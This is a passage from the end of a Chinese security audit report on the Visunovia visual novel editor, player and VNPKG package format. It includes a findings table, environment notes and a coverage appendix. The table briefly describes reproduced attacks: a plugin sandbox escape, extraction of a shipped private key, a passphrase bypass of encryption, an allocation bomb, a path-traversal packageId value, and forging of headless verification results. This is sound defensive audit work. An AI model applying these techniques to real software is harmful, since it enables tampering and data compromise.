| **IL facade 非白名单**（PLG-9） | `System.Math::constructor` → `allow`，解释器返回宿主 realm 的 `Array` |
| **私钥可提取**（PKG-1） | 4 行 Node 得到有效 PKCS#8 X25519 私钥，导出公钥与 `PUBLIC_KEY_RAW` **逐字节相等**；同一分享串以明文存在于已发布 `app.asar` |
| **口令层取代 ECIES**（SEC-7） | 仅用公开头部 + 口令，**无密钥无 Player** 解封并完整解密 14 个条目 |
| **长度字段分配炸弹**（PKG-2） | 39,119 字节文件 → RSS +512.3 MB / arrayBuffers +512.0 MB，且发生在密钥校验**之前**（报错为 `EWRONGKEY`） |
| **`packageId` 穿越**（PKG-3） | `packageId="../../vn-write-proof"` → 存档目录逃出 `userData`；`POST /saves/write` 返回 200 并在目标目录创建 `.sav.json` |
| **headless 结论伪造**（SEC-6） | 包内脚本 patch `JSON.stringify` 强制 `ok:true` + 清空 `errors[]` → `exit=0`、`verify-packed-player.cjs` 判 PASS、上报 errors 为空 |
| **GCM 失败被吞**（ENG-12） | 翻转脚本条目一个字节 → `readScene` 返回 `data.code === ""` 且无错误，`--headless-run` 仍 `ok:true exit 0` |
| **空包通过校验**（PKG-6） | 零场景包：`{"ok":true,"scenes":[]}`，`exit=0` |
| **缺失/篡改资产通过校验**（PKG-5） | 引用不存在资产、翻转 PNG 一个字节 → 两种模式均 `ok:true exit 0` |

### A.7 环境注意

本机会话继承 `ELECTRON_RUN_AS_NODE=1`。若在该变量存在时运行播放器二进制，Electron 会以纯 Node 语义启动：`VisunoviaPlayer.exe --selftest x.vnpkg` 报 `bad option: --selftest`（退出码 9），裸 `.vnpkg` 参数会被当作 JS 脚本执行。复现播放器相关结论前必须清除该变量。`scripts/verify-packed-player.cjs:23` **没有**清除它，会在此环境下产生假失败（PKG-8）。

---

## 附录 B：审计分工与覆盖边界

| 模块 | 覆盖方式 |
|---|---|
| 编辑器主进程 / 后端 / HTTP / MCP / 插件注册表 | 全量阅读 + 针对性运行 |
| 插件沙箱（JS/WASM/IL） | 全量阅读 + **沙箱逃逸与扫描器放行实证** |
| 编辑器渲染器（48 文件） | 重点组件全量阅读 + 全仓库 sink 检索（`v-html`/`new Function`/`eval`/`:src`/`window.open`）+ i18n 程序化比对 |
| 播放器与 VNPKG | 全量阅读 + 对**已发布二进制与库代码**复现（私钥提取、口令层绕过、分配炸弹、目录穿越、headless 伪造） |
| 解释器 | 全量阅读 + 对真实 `engine-core.mjs` 运行探针（端口回退、变量语义、存档重放、历史容量、PO 解析等） |

**未覆盖 / 无法从代码确定**：

- 渲染器打包产物（`www_build`/`www_player_build` 内的 `new Function` 注入点已通过 grep 确认，但主题 HTML/CSS 注入细节、iframe 是否继承 preload 桥未逐一验证）。
- 本 Node/Electron 构建下 X25519 小阶点的具体行为（未构造出利用）。
- 真实用户工程的规模与分布（性能结论基于代码复杂度分析，未做大工程实测）。
- `@baklavajs/renderer-vue` 不在 `node_modules` 中，`editor.hooks.load` 的精确语义未能核实（涉及 M 级的"整图重挂载"推断）。

---

*报告结束。标注【实证】的结论均已在本机复现；其余为代码级确认或工具实测，已在正文注明。审计过程未修改任何项目文件。*
